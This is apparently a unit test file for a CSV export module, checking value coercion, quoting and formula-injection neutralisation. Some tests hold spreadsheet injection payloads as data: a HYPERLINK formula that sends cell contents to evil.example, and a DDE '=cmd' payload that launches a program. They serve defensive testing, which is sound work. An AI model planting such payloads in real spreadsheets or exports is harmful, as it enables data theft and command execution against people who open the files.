/**
 * Copyright (c) 2025-2026 ESSENTIAL SERVICES
 *
 * This source code is licensed under the Business Source License 1.1
 * found in the LICENSE.md file in the root directory of this source tree.
 */

import { describe, expect, test } from 'bun:test'
import {
  coerceCsvValue,
  escapeCsvCell,
  escapeCsvField,
  neutraliseCsvFormula,
  serializeRowsToCsv,
} from './csv-format'

describe('coerceCsvValue', () => {
  test('renders an absent value as the empty field rather than the word null', () => {
    expect(coerceCsvValue(null)).toBe('')
    expect(coerceCsvValue(undefined)).toBe('')
  })

  test('renders scalars through String, so a false is written rather than dropped', () => {
    expect(coerceCsvValue('cron')).toBe('cron')
    expect(coerceCsvValue(0)).toBe('0')
    expect(coerceCsvValue(false)).toBe('false')
  })

  test('joins an array on a comma-space, matching the server export', () => {
    expect(coerceCsvValue(['a', 'b'])).toBe('a, b')
    expect(coerceCsvValue([])).toBe('')
  })

  test('prefers an attachment url, then its name, over a stringified object', () => {
    expect(coerceCsvValue({ url: '/files/a.pdf', name: 'a.pdf' })).toBe('/files/a.pdf')
    expect(coerceCsvValue({ name: 'a.pdf' })).toBe('a.pdf')
  })

  test('stringifies an unrecognised object rather than writing [object Object]', () => {
    expect(coerceCsvValue({ value: 3, displayValue: 'three' })).toBe(
      '{"value":3,"displayValue":"three"}'
    )
  })

  test('renders a Date as its ISO instant', () => {
    expect(coerceCsvValue(new Date('2026-09-16T08:30:00.000Z'))).toBe('2026-09-16T08:30:00.000Z')
  })
})

describe('escapeCsvField', () => {
  test('leaves an ordinary field unquoted', () => {
    expect(escapeCsvField('nightly-digest')).toBe('nightly-digest')
    expect(escapeCsvField('')).toBe('')
  })

  test('quotes a field carrying the delimiter', () => {
    expect(escapeCsvField('Acme, Inc')).toBe('"Acme, Inc"')
  })

  test('quotes a field carrying a line break, either flavour', () => {
    expect(escapeCsvField('line one\nline two')).toBe('"line one\nline two"')
    expect(escapeCsvField('line one\r\nline two')).toBe('"line one\r\nline two"')
  })

  test('doubles an inner quote and wraps the result', () => {
    expect(escapeCsvField('say "hi"')).toBe('"say ""hi"""')
  })
})

describe('escapeCsvField with a delimiter', () => {
  test('quotes a field carrying the active delimiter, and only that one', () => {
    expect(escapeCsvField('urgent|follow-up', '|')).toBe('"urgent|follow-up"')
    expect(escapeCsvField('Acme, Inc', '|')).toBe('Acme, Inc')
  })
})

describe('escapeCsvCell — formula neutralisation', () => {
  test('prefixes a string starting with each formula character', () => {
    expect(escapeCsvCell('=1+1')).toBe("'=1+1")
    expect(escapeCsvCell('+1')).toBe("'+1")
    expect(escapeCsvCell('-1')).toBe("'-1")
    expect(escapeCsvCell('@cmd')).toBe("'@cmd")
    expect(escapeCsvCell('\tPadded')).toBe("'\tPadded")
  })

  test('leaves an ordinary string, and a trigger character past the first, alone', () => {
    expect(escapeCsvCell('Acme Corp')).toBe('Acme Corp')
    expect(escapeCsvCell('a=b')).toBe('a=b')
    expect(escapeCsvCell('')).toBe('')
  })

  test('writes a number as-is, negative included', () => {
    expect(escapeCsvCell(-5)).toBe('-5')
    expect(escapeCsvCell(-1.5)).toBe('-1.5')
    expect(escapeCsvCell(BigInt(-7))).toBe('-7')
  })

  test('writes text from a column declared numeric as-is', () => {
    expect(escapeCsvCell('-5.00', { numeric: true })).toBe('-5.00')
  })

  test('still prefixes a numeric-looking string the column does not declare numeric', () => {
    expect(escapeCsvCell('-5')).toBe("'-5")
    expect(escapeCsvCell('+33 6 39 98 56 78')).toBe("'+33 6 39 98 56 78")
  })

  test('prefixes the text an array or object coerces to', () => {
    expect(escapeCsvCell(['=a', 'b'])).toBe(`"'=a, b"`)
    expect(escapeCsvCell({ name: '=evil.pdf' })).toBe("'=evil.pdf")
  })

  test('puts the prefix inside the RFC 4180 quotes and doubles inner quotes', () => {
    expect(escapeCsvCell('=HYPERLINK("https://evil.example/?"&A2,"Open")')).toBe(
      '"\'=HYPERLINK(""https://evil.example/?""&A2,""Open"")"'
    )
    expect(escapeCsvCell('\rReturn Ltd')).toBe('"\'\rReturn Ltd"')
    expect(escapeCsvCell("=cmd|' /C calc'!A0")).toBe("'=cmd|' /C calc'!A0")
  })

  test('quotes on the delimiter in use after prefixing', () => {
    expect(escapeCsvCell("=cmd|' /C calc'!A0", { delimiter: '|' })).toBe(`"'=cmd|' /C calc'!A0"`)
  })
})

describe('neutraliseCsvFormula', () => {
  test('prefixes a formula string and passes every other value through', () => {
    expect(neutraliseCsvFormula('=1+1')).toBe("'=1+1")
    expect(neutraliseCsvFormula('Acme')).toBe('Acme')
    expect(neutraliseCsvFormula(-5)).toBe(-5)
    expect(neutraliseCsvFormula(null)).toBe(null)
  })
})

describe('serializeRowsToCsv', () => {
  test('writes the column ids as the header and one line per row', () => {
    const csv = serializeRowsToCsv(
      ['name', 'trigger'],
      [
        { name: 'nightly-digest', trigger: 'cron', state: 'active' },
        { name: 'weekly-digest', trigger: 'cron', state: 'active' },
      ]
    )
    expect(csv).toBe('name,trigger\nnightly-digest,cron\nweekly-digest,cron\n')
  })

  test('reads only the named columns, so a hidden one stays out of the file', () => {
    const csv = serializeRowsToCsv(['name'], [{ name: 'nightly-digest', state: 'active' }])
    expect(csv).toBe('name\nnightly-digest\n')
    expect(csv).not.toContain('active')
  })

  test('writes an empty field where the row has no such key', () => {
    expect(serializeRowsToCsv(['a', 'b'], [{ a: 1 }])).toBe('a,b\n1,\n')
  })

  test('escapes per field, so an embedded comma cannot invent a column', () => {
    const csv = serializeRowsToCsv(['client'], [{ client: 'Acme, Inc' }])
    expect(csv).toBe('client\n"Acme, Inc"\n')
    expect(csv.trim().split('\n')).toHaveLength(2)
  })

  test('neutralises a formula cell and leaves a number cell bare', () => {
    expect(serializeRowsToCsv(['name', 'balance'], [{ name: '=1+1', balance: -5 }])).toBe(
      "name,balance\n'=1+1,-5\n"
    )
  })

  test('emits the header alone when no row is selected', () => {
    expect(serializeRowsToCsv(['name', 'trigger'], [])).toBe('name,trigger\n')
  })
})
